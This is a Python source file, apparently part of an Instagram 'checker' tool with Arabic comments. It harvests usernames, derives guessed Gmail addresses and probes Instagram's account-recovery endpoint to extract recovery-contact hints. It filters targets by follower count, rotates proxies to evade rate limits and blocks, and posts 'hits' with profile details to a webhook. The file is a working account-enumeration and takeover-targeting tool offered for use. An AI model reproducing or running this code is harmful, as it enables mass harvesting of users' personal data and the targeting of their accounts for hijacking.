    if verdict in ("HIT", "EXISTS"):
        return verdict, rec
    if verdict == "FREE":
        return "FREE", None

    # ما حسم → المسار الثاني
    user = mail.split("@")[0]
    v2 = route_profile(ident, user)
    ROUTES.report("profile", v2 in ("FREE", "EXISTS"))
    return v2, None


# ============================================================
#  ويب هوك
# ============================================================
class Notifier(object):
    def __init__(self, webhook_url="", gif_url=None):
        self.webhook_url = (webhook_url or "").strip().strip('"').strip("'")
        self.gif_url = gif_url
        self.lock = threading.Lock()

    def enabled(self):
        return self.webhook_url.startswith(("http://", "https://"))

    def send(self, text, gif_url=None):
        with self.lock:
            try:
                with open(HITS_FILE, "a", encoding="utf-8") as f:
                    f.write(text + "\n\n")
            except Exception:
                pass
            if not self.enabled():
                return False
            payload = {"content": text}
            img = gif_url if gif_url is not None else self.gif_url
            if img:
                payload["embeds"] = [{"image": {"url": img}}]
            try:
                r = requests.post(self.webhook_url, json=payload, timeout=15)
                return r.status_code in (200, 204)
            except Exception:
                return False

    def test(self):
        test_msg = (
            "**اشتغلت الاداه**\n"
            "**اي صيد ينصاد ينرسلك علطول على الويب هوك**\n\n"
            f"{DEV_NAME}"
        )
        return self.send(test_msg, self.gif_url)


NOTIFIER = Notifier(gif_url=GIF_URL)


def hit_message(user, mail, rec):
    if not user.get("username"):
        return (
            "INSTAGRAM HIT\n"
            "------------------------------\n"
            "EMAIL      :  %s\n"
            "RECOVERY   :  %s\n"
            "------------------------------\n"
            "%s"
        ) % (mail, rec or "Not Found", DEV_NAME)
    return (
        "INSTAGRAM HITS\n"
        "------------------------------\n"
        "NAME       :  %s\n"
        "USERNAME   :  @%s\n"
        "EMAIL      :  %s\n"
        "RECOVERY   :  %s\n"
        "FOLLOWERS  :  %s\n"
        "POSTS      :  %s\n"
        "PRIVATE    :  %s\n"
        "LINK       :  instagram.com/%s\n"
        "------------------------------\n"
        "%s"
    ) % (user.get("full_name") or "N/A", user.get("username"), mail,
         rec or "Not Found", user.get("followers") or 0,
         user.get("media_count") or 0, user.get("is_private"),
         user.get("username"), DEV_NAME)


# ============================================================
#  المحرك
# ============================================================
class Engine(object):
    def __init__(self, store, workers=WORKERS, ui=None, queue_in=None):
        self.store = store
        self.workers = max(1, min(60, int(workers)))
        self.ui = ui or UI()
        self.threads = []
        self.queue = queue_in
        self._local = threading.local()

    # ---------- الهوية ----------
    def identity(self, force_new=False):
        ident = getattr(self._local, "ident", None)
        if ident is not None and (force_new or ident.needs_rotation()):
            ident.close()
            ident = None
        if ident is None:
            ident = Identity()
            self._local.ident = ident
        return ident

    # ---------- العامل ----------
    def worker(self, wid):
        if self.queue is not None:
            return self.worker_emails()
        while not STOP.is_set():
            ident = None
            try:
                ident = self.identity()
                user = harvest(ident)
                if not user:
                    GOV.ok()
                    continue

                name = user["username"]
                if SKIP_UNDERSCORE and "_" in name:
                    STATS.bump("skipped")
                    continue
                if len(name) < MIN_USERNAME_LEN:
                    STATS.bump("skipped")
                    continue
                bio = (user.get("biography") or "").lower()
                if any(k in bio for k in SKIP_BIO_KEYWORDS):
                    STATS.bump("skipped")
                    continue
                if (user.get("followers") or 0) < MIN_FOLLOWERS:
                    STATS.bump("skipped")
                    continue

                mail = name + "@gmail.com"
                if self.store.already(mail):
                    continue
                STATS.set_mail(mail)

                verdict, rec = check_mail(ident, mail)
                if verdict == "HIT":
                    GOV.ok()
                    STATS.bump("hits")
                    STATS.bump("good")
                    self.store.mark(mail, name, user.get("followers"), "HIT")
                    self.store.add_hit(mail, rec, name)
                    NOTIFIER.send(hit_message(user, mail, rec))
                    self.ui.event(self.ui.paint("green", "[HIT] %s  ->  %s" % (mail, rec or "-")))
                elif verdict == "EXISTS":
                    GOV.ok()
                    STATS.bump("good")
                    self.store.mark(mail, name, user.get("followers"), "EXISTS")
                    self.ui.event(self.ui.paint("cyan", "[OK ] %s" % mail))
                elif verdict == "FREE":
                    GOV.ok()
                    STATS.bump("taken")
                    self.store.mark(mail, name, user.get("followers"), "FREE")
                else:
                    STATS.bump("bad")
                    self.store.mark(mail, name, user.get("followers"), "UNKNOWN")

            except Limit:
                STATS.bump("limit")
                pen = GOV.nope()
                if ident is not None:
                    ident.health = 0
                    PROXIES.mark_bad(ident.proxy)
                    self.ui.event(self.ui.paint("red", "[-] limit -> resting %.0fs" % pen))
                self.identity(force_new=True)
            except Blocked:
                STATS.bump("limit")
                self.identity(force_new=True)
            except Exception:
                STATS.bump("bad")
                time.sleep(0.3 + random.random() * 0.4)

    # ---------- عامل قائمة الإيميلات ----------
    def worker_emails(self):
        while not STOP.is_set():
            try:
                mail = self.queue.get_nowait()
            except queue.Empty:
                return
            if self.store.already(mail):
                continue
            STATS.set_mail(mail)
            try:
                ident = self.identity()
                verdict, rec = check_mail(ident, mail)
            except Limit:
                STATS.bump("limit")
                pen = GOV.nope()
                self.identity(force_new=True)
                self.queue.put(mail)
                self.ui.event(self.ui.paint("red", "[-] limit -> %.0fs" % pen))
                continue
            except Exception:
                STATS.bump("bad")
                continue

            if verdict == "HIT":
                GOV.ok()
                STATS.bump("hits")
                STATS.bump("good")
                user = {"username": "", "followers": 0, "is_private": None,
                        "media_count": 0, "full_name": ""}
                self.store.mark(mail, "", 0, "HIT")
                self.store.add_hit(mail, rec, "")
                NOTIFIER.send(hit_message(user, mail, rec))
                self.ui.event(self.ui.paint("green", "[HIT] %s  ->  %s" % (mail, rec or "-")))
            elif verdict == "EXISTS":
                GOV.ok()
                STATS.bump("good")
                self.store.mark(mail, "", 0, "EXISTS")
                self.ui.event(self.ui.paint("cyan", "[OK ] %s" % mail))
            elif verdict == "FREE":
                GOV.ok()
                STATS.bump("taken")
                self.store.mark(mail, "", 0, "FREE")
            else:
                STATS.bump("bad")
                self.store.mark(mail, "", 0, "UNKNOWN")

    # ---------- التشغيل ----------
    def run(self, duration=None):
        ui = self.ui
        self._t0 = time.time()
        for i in range(self.workers):
            t = threading.Thread(target=self.worker, args=(i,), daemon=True)
            t.start()
            self.threads.append(t)

        last = 0.0
        while not STOP.is_set():
            time.sleep(0.5)
            now = time.time()
            if now - last >= 1.0:
                last = now
                ui.status(STATS.snapshot(GOV.current_rps()))
            if duration and (now - self._t0) > duration:
                STOP.set()

    def stop(self):
        STOP.set()
        for t in self.threads:
            t.join(timeout=1.0)


# ============================================================
#  فحص المسارات (تقرير: وين يشتغل من عندك)
# ============================================================
def cmd_probe_routes(ui=None):
    """يخبرك بصدق أي مسار يشتغل من اتصالك/بروكسيك، وبأي كود رد."""
    ui = ui or UI()
    ui.event(ui.paint("cyan", "route probe (5 tries each)..."))
    ident = Identity()
    report = []
    for name, fn in (("id_info", route_id_info), ("graphql", route_graphql)):
        codes = {}
        for _ in range(5):
            try:
                fn(ident)
            except Limit:
                codes["429"] = codes.get("429", 0) + 1
            except Exception:
                codes["ERR"] = codes.get("ERR", 0) + 1
            else:
                code = str(LAST_STATUS.get(name, "?"))
                if LAST_HTML.get(name):
                    code += "html"
                codes[code] = codes.get(code, 0) + 1
            time.sleep(0.6)
        report.append((name, codes))
    codes = {}
    for _ in range(5):
        try:
            route_reset(ident, "probe%d@gmail.com" % random.randint(10 ** 5, 10 ** 9))
        except Limit:
            codes["429"] = codes.get("429", 0) + 1
        except Exception:
            codes["ERR"] = codes.get("ERR", 0) + 1
        else:
            code = str(LAST_STATUS.get("reset", "?"))
            codes[code] = codes.get(code, 0) + 1
        time.sleep(0.6)
    report.append(("reset", codes))
    ident.close()

    for name, codes in report:
        body = "  ".join("%s x%d" % (k, v) for k, v in sorted(codes.items()))
        ok = codes.get("200", 0) > 0
        state = "OK" if ok else ("LIMIT" if codes.get("429") else "NO-200")
        ui.event("%-9s %-8s %s" % (name, ui.paint("green" if ok else "yellow", state), body))

    ui.event(ui.paint("dim", "200 = json ok | 200html = login wall | 404 = no result | 429 = blocked"))
    ui.event(ui.paint("dim", "all 429? your IP is blocked - need residential/mobile proxy"))


# ============================================================
#  اختبار ذاتي (بدون انستقرام - سيرفر وهمي محلي)
# ============================================================
def cmd_selftest(ui=None):
    import http.server
    import socketserver

    ui = ui or UI(plain=True)
    ui.event("selftest: starting local mock server...")

    class H(http.server.BaseHTTPRequestHandler):
        protocol_version = "HTTP/1.1"

        def log_message(self, *a):
            pass

        def _send(self, code, body=b"", ctype="application/json", cookies=()):
            self.send_response(code)
            self.send_header("Content-Type", ctype)
            self.send_header("Content-Length", str(len(body)))
            for c in cookies:
                self.send_header("Set-Cookie", c)
            self.end_headers()
            self.wfile.write(body)

        def do_GET(self):
            if self.path == "/" or self.path.startswith("/accounts/"):
                html = (b'<html><script>{"LSD",[],{"token":"MOCKLSD123"}}</script>'
                        b'<meta name="csrf" content="x"></html>')
                self._send(200, html, "text/html", cookies=(
                    "csrftoken=MOCKCSRF; Path=/",
                    "mid=MOCKMID; Path=/",
                    "ds_user_id=0; Path=/",
                ))
                return
            m = re.match(r"/api/v1/users/(\d+)/info/", self.path)
            if m:
                n = int(m.group(1)) % 10
                if n == 0:
                    self._send(429, b'{"message":"Please wait a few minutes","status":"fail"}')
                elif n in (2, 3, 4):
                    self._send(404, b'{"message":"user not found"}')
                else:
                    uid = m.group(1)[-6:]
                    body = json.dumps({"user": {
                        "username": "mockuser%s0%d" % (uid, n),
                        "follower_count": 1200 + n,
                        "biography": "hello",
                        "full_name": "Mock User",
                        "media_count": 30,
                        "is_private": False,
                        "pk": int(uid),
                    }}).encode()
                    self._send(200, body)
                return
            if self.path.startswith("/api/v1/users/web_profile_info/"):
                self._send(404, b'{"message":"not found"}')
                return
            self._send(404, b"{}")

        def do_POST(self):
            length = int(self.headers.get("Content-Length") or 0)
            raw = self.rfile.read(length) if length else b""
            if "account_recovery_send_ajax" in self.path:
                n = (len(raw) + random.randint(0, 2)) % 5
                if n == 0:
                    self._send(429, b'{"message":"Please wait a few minutes","status":"fail"}')
                elif n in (1, 2):
                    body = json.dumps({"status": "ok",
                                       "obfuscated_email": "m***@gmail.com"}).encode()
                    self._send(200, body)
                else:
                    self._send(200, b'{"status":"fail","message":"No users found"}')
                return
            self._send(200, b"{}")

    srv = socketserver.ThreadingTCPServer(("127.0.0.1", 0), H)
    srv.daemon_threads = True
    port = srv.server_address[1]
    th = threading.Thread(target=srv.serve_forever, daemon=True)
    th.start()

    set_base("http://127.0.0.1:%d" % port, "http://127.0.0.1:%d" % port)
    Gov_reset()
    store = Store(":memory:")
    eng = Engine(store, workers=4, ui=ui)
    STOP.clear()
    t0 = time.time()
    eng.run(duration=12)
    snap = STATS.snapshot()
    srv.shutdown()
    ui.event("selftest: %.1fs  %s" % (time.time() - t0,
                                      " ".join("%s=%d" % (k, snap[k]) for k in Stats.FIELDS)))
    ok = (snap["good"] + snap["taken"] + snap["bad"] + snap["limit"]) > 0
    ui.event("selftest: %s" % ("PASS" if ok else "FAIL"))
    return 0 if ok else 1


def Gov_reset():
    global GOV
    GOV = Governor(RPS_START)



MAIL_RE = re.compile(r"^[A-Za-z0-9._%+\-]+@[A-Za-z0-9.\-]+\.[A-Za-z]{2,}$")


def load_email_list(path):
    mails, seen = [], set()
    try:
        with open(path, "r", encoding="utf-8", errors="ignore") as f:
            lines = f.readlines()
    except Exception:
        return []
    for line in lines:
        line = line.strip().replace(",", " ").replace(";", " ").replace("|", " ")
        for token in line.split():
            if MAIL_RE.match(token) and token.lower() not in seen:
                seen.add(token.lower())
                mails.append(token)
    return mails


def cmd_emails(path, workers, ui, duration=None):
    mails = load_email_list(path)
    if not mails:
        ui.event(ui.paint("red", "no valid email found in %s" % path))
        return 1
    q = queue.Queue()
    for m in mails:
        q.put(m)
    ui.event(ui.paint("cyan", "list: %d emails" % len(mails)))
    store = Store()
    eng = Engine(store, workers=workers, ui=ui, queue_in=q)
    STOP.clear()
    try:
        eng.run(duration=duration)
    except KeyboardInterrupt:
        pass
    finally:
        STOP.set()
    snap = STATS.snapshot()
    ui.event(ui.paint("bold", "done: HIT=%d GOOD=%d TAKEN=%d BAD=%d LIMIT=%d"
                      % (snap["hits"], snap["good"], snap["taken"],
                         snap["bad"], snap["limit"])))
    ROUTES.save()
    return 0

# ============================================================
#  الواجهة
# ============================================================
def ask(text, default=None):
    try:
        val = input(text).strip()
    except (EOFError, KeyboardInterrupt):
        print()
        STOP.set()
        sys.exit(0)
    if not val and default is not None:
        return default
    return val


def main():
    ap = argparse.ArgumentParser(add_help=True, description="INSTA CHECKER v3 - By 2019")
    ap.add_argument("--workers", type=int, default=None)
    ap.add_argument("--webhook", default=None)
    ap.add_argument("--no-ui", action="store_true")
    ap.add_argument("--fetch-proxies", action="store_true")
    ap.add_argument("--check-proxies", action="store_true")
    ap.add_argument("--routes", action="store_true")
    ap.add_argument("--emails", default=None, help="email list file to check directly")
    ap.add_argument("--cookies", default=None, help="cookies file (sessionid) - optional")
    ap.add_argument("--duration", type=int, default=None, help="run duration in seconds")
    ap.add_argument("--selftest", action="store_true")
    ap.add_argument("--proxies", default=None, metavar="PATH",
                    help="proxy list file (any path). default: proxies.txt next to this script")
    args = ap.parse_args()

    global PROXY_FILE
    if args.proxies:
        PROXY_FILE = os.path.abspath(os.path.expanduser(args.proxies))

    ui = UI(plain=args.no_ui or args.selftest or args.fetch_proxies or args.check_proxies)

    if args.selftest:
        return cmd_selftest(ui)
    if args.fetch_proxies:
        cmd_fetch_proxies(ui=ui)
        return 0
    if args.check_proxies:
        cmd_check_proxies(ui=ui)
        return 0
    if args.routes:
        PROXIES.load()
        cmd_probe_routes(ui=ui)
        return 0

    # ---------- إقلاع ----------
    proxies = PROXIES.load()
    jars = load_cookies(args.cookies or COOKIE_FILE)
    COOKIE_JARS.extend(jars)
    ui.banner(proxies, args.workers or WORKERS)
    if jars:
        ui.event(ui.paint("green", "cookies: %d set(s) loaded" % len(jars)))

    if not proxies:
        ui.event(ui.paint("yellow", "! no proxies.txt - running on your own IP."))
        ui.event(ui.paint("dim", "  better: python %s --fetch-proxies" % os.path.basename(sys.argv[0])))

    webhook_url = args.webhook if args.webhook is not None else ask(" WEBHOOK : ")
    raw_workers = args.workers
    if raw_workers is None:
        raw_workers = ask(" WORKERS [%d] : " % WORKERS, str(WORKERS))
    try:
        workers = max(1, min(60, int(raw_workers)))
    except Exception:
        workers = WORKERS

    NOTIFIER.webhook_url = webhook_url
    if NOTIFIER.enabled():
        ok = NOTIFIER.test()
        ui.event(ui.paint("green" if ok else "red",
                          "webhook: %s" % ("OK" if ok else "FAIL (check webhook url)")))
    else:
        ui.event(ui.paint("yellow", "webhook: off - hits saved to %s" % HITS_FILE))

    if args.emails:
        return cmd_emails(args.emails, workers, ui, args.duration)

    store = Store()
    seen, hits = store.counts()
    ui.event(ui.paint("dim", "state.db: %d seen before / %d hits" % (seen, hits)))
    ui.event(ui.paint("cyan", "running... Ctrl+C to stop"))

    engine = Engine(store, workers=workers, ui=ui)
    try:
        engine.run(duration=args.duration)
    except KeyboardInterrupt:
        pass
    finally:
        STOP.set()
        snap = STATS.snapshot(GOV.current_rps())
        ui.status(snap, force=True)
        ui.event("")
        ui.event(ui.paint("bold", "stopped. HITS=%d GOOD=%d TAKEN=%d LIMIT=%d BAD=%d SKIP=%d"
                          % (snap["hits"], snap["good"], snap["taken"], snap["limit"],
                             snap["bad"], snap["skipped"])))
        ROUTES.save()
    return 0


if __name__ == "__main__":
    try:
        sys.exit(main() or 0)
    except KeyboardInterrupt:
        print()
